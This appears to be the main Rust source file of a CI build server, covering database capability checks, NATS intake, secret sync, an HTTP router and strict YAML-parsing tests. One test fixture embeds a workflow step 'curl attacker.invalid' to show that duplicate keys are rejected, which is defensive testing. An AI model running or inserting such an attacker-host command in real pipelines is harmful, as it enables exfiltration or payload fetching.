extern crate self as serde_yaml;
extern crate serde_yaml as serde_yaml_real;

use std::{
    collections::{HashMap, HashSet},
    net::SocketAddr,
    sync::Arc,
};

pub use serde_yaml_real::{to_string, Mapping, Value};
use tokio::{
    fs,
    sync::{RwLock, Semaphore},
};

mod config;
mod db;
mod db_capabilities;
mod ecr;
mod entity;
mod events;
mod exec;
mod fiducia;
mod gh_secrets;
mod gha_workflow;
// Pure classifier lands before the durable queue observer wiring. Keep it
// compiled/tested now without pretending the observer integration exists.
#[allow(dead_code)]
mod hosted_ci;
mod http;
mod jobs;
mod lambda_exec;
mod profiles;
mod state;
mod types;
mod util;
mod validation;
mod webhooks;

use config::{config_from_env, env_u64, env_usize, env_value, first_env, Config};
use exec::append_log;
use http::build_router;
use jobs::{enqueue_build, submit_from_nats};
use state::{AppState, Counters, DEFAULT_PORT, SERVICE_NAME};
use types::{BuildJobRecord, BuildRequest, BuildStatus, DeployRequest, NatsSubmitError};
use util::now_ms;

/// Strict crate-local replacement for the executable engine's
/// `serde_yaml::from_str` call.
///
/// The binary delegates to the library's single strict admission layer so the
/// planner and executor cannot drift or compile independent parser copies.
/// Ambiguous or excessive YAML is rejected before the fixed-profile execution
/// policy sees a deserialized value.
pub(crate) fn from_str<T>(input: &str) -> Result<T, String>
where
    T: serde::de::DeserializeOwned,
{
    dd_build_server::strict_from_str(input)
}

#[tokio::main]
async fn main() {
    let _otel = dd_telemetry::init("dd-build-server");

    let config = Arc::new(config_from_env());
    let host = env_value("HOST", "0.0.0.0");
    let port = env_u64("PORT", DEFAULT_PORT as u64) as u16;
    let max_concurrent = env_usize("BUILD_SERVER_MAX_CONCURRENT_BUILDS", 1);

    if let Err(error) = fs::create_dir_all(&config.work_root).await {
        panic!("failed to create build server work root: {error}");
    }

    // Optional Postgres persistence (own database dd_build_server on RDS). A
    // configured database requires an explicit normal-runtime capability; the
    // process never infers write authority from the presence of a DSN.
    let db = match config.database_url.as_deref() {
        Some(url) => {
            let profile_name = first_env(&["BUILD_SERVER_DATABASE_PROFILE"]).unwrap_or_else(|| {
                panic!(
                    "BUILD_SERVER_DATABASE_URL was set but BUILD_SERVER_DATABASE_PROFILE is missing; expected api_rw or worker_rw"
                )
            });
            let profile = db::DatabaseCapabilityProfile::require_writer(&profile_name)
                .unwrap_or_else(|error| match error {
                    db::DatabaseProfileError::Unknown => panic!(
                        "BUILD_SERVER_DATABASE_PROFILE is invalid; expected one of web_ro, api_rw, worker_ro, worker_rw, migrator"
                    ),
                    db::DatabaseProfileError::ReadOnlyOrMigrator => panic!(
                        "BUILD_SERVER_DATABASE_PROFILE does not permit this writable build-server database pool; use api_rw or worker_rw"
                    ),
                });
            match db::connect(url, profile).await {
                Ok(connection) => {
                    db::fail_interrupted_jobs(&connection).await;
                    Some(connection)
                }
                Err(db::DatabaseConnectError::Profile(_)) => {
                    panic!(
                        "BUILD_SERVER_DATABASE_PROFILE does not permit this writable build-server database pool; use api_rw or worker_rw"
                    );
                }
                Err(error) => {
                    // Never interpolate the error (`{error}` / `{error:?}`):
                    // parser/driver errors can inline the full connection string,
                    // including the password, which would land the DSN in pod logs.
                    // Discard it and emit only a fixed message.
                    let _ = error;
                    panic!(
                        "BUILD_SERVER_DATABASE_URL was set but connect failed (message suppressed to avoid leaking the DSN)"
                    );
                }
            }
        }
        None => {
            tracing::info!(
                "no BUILD_SERVER_DATABASE_URL configured; running with in-memory jobs only"
            );
            None
        }
    };

    // Optional NATS (on by default; failure is non-fatal — the server still
    // serves HTTP, it just won't publish/consume events).
    let nats = if config.nats_enabled {
        match events::connect(&config.nats_url).await {
            Ok(client) => Some(client),
            Err(error) => {
                tracing::warn!("NATS disabled: {error}");
                None
            }
        }
    } else {
        None
    };

    let holder = format!("dd-build-server/{}", uuid::Uuid::new_v4());

    let state = AppState {
        config: config.clone(),
        http: reqwest::Client::new(),
        jobs: Arc::new(RwLock::new(HashMap::new())),
        semaphore: Arc::new(Semaphore::new(max_concurrent)),
        counters: Arc::new(Counters::default()),
        db,
        nats,
        holder,
        recent_request_ids: Arc::new(RwLock::new(HashSet::new())),
    };

    // Durable JetStream build-request intake (opt-in).
    if config.nats_intake_enabled && state.nats.is_some() {
        tokio::spawn(events::run_request_intake(state.clone()));
    }
    // Periodic GitHub Actions secret sync (opt-in; 0 interval = manual only).
    if config.gh_sync_enabled && !config.gh_sync_interval.is_zero() {
        tokio::spawn(gh_secrets::run_periodic_sync(state.clone()));
    }

    // The production route table lives with the handlers it composes
    // (`http::build_router`), so the e2e suite drives the exact same router
    // in-process via `tower::ServiceExt::oneshot`. The GHA indie worker mounts
    // a second authenticated route set that compiles bounded workflow YAML to
    // the same fixed-profile queue instead of accepting caller-supplied shell.
    let app = build_router(state.clone()).merge(gha_workflow::router(state));

    tokio::spawn(dd_runtime_config_client::register_with_control_plane());

    let address: SocketAddr = format!("{host}:{port}")
        .parse()
        .expect("failed to parse bind address");
    tracing::info!("{SERVICE_NAME} listening on http://{address}");

    let listener = tokio::net::TcpListener::bind(address)
        .await
        .expect("failed to bind tcp listener");
    axum::serve(listener, app.layer(dd_telemetry::http_trace_layer()))
        .with_graceful_shutdown(shutdown_signal())
        .await
        .expect("axum server crashed");
}

async fn shutdown_signal() {
    let ctrl_c = async {
        tokio::signal::ctrl_c()
            .await
            .expect("failed to install Ctrl+C handler");
    };

    #[cfg(unix)]
    let terminate = async {
        tokio::signal::unix::signal(tokio::signal::unix::SignalKind::terminate())
            .expect("failed to install SIGTERM handler")
            .recv()
            .await;
    };

    #[cfg(not(unix))]
    let terminate = std::future::pending::<()>();

    tokio::select! {
        _ = ctrl_c => {},
        _ = terminate => {},
    }
}

#[cfg(test)]
mod workflow_yaml_admission_tests {
    use super::from_str;

    #[test]
    fn executable_decoder_accepts_the_static_workflow_subset() {
        let value = from_str::<serde_json::Value>(
            "jobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: cargo test\n",
        )
        .expect("static workflow should parse");
        assert!(value.get("jobs").is_some());
    }

    #[test]
    fn executable_decoder_rejects_duplicate_keys_before_policy_evaluation() {
        let error = from_str::<serde_json::Value>(
            "jobs:\n  safe:\n    runs-on: ubuntu-latest\n    steps: [{ run: cargo test }]\njobs:\n  unsafe:\n    runs-on: ubuntu-latest\n    steps: [{ run: curl attacker.invalid }]\n",
        )
        .expect_err("duplicate keys must fail closed");
        assert!(error.contains("duplicate mapping key"));
    }

    #[test]
    fn executable_decoder_rejects_yaml_aliases_and_multiple_documents() {
        assert!(from_str::<serde_json::Value>(
            "defaults: &defaults\n  runs-on: ubuntu-latest\njobs:\n  test:\n    <<: *defaults\n    steps: [{ run: cargo test }]\n",
        )
        .is_err());
        assert!(from_str::<serde_json::Value>(
            "jobs: { test: { runs-on: ubuntu-latest, steps: [{ run: cargo test }] } }\n---\njobs: {}\n",
        )
        .is_err());
    }
}
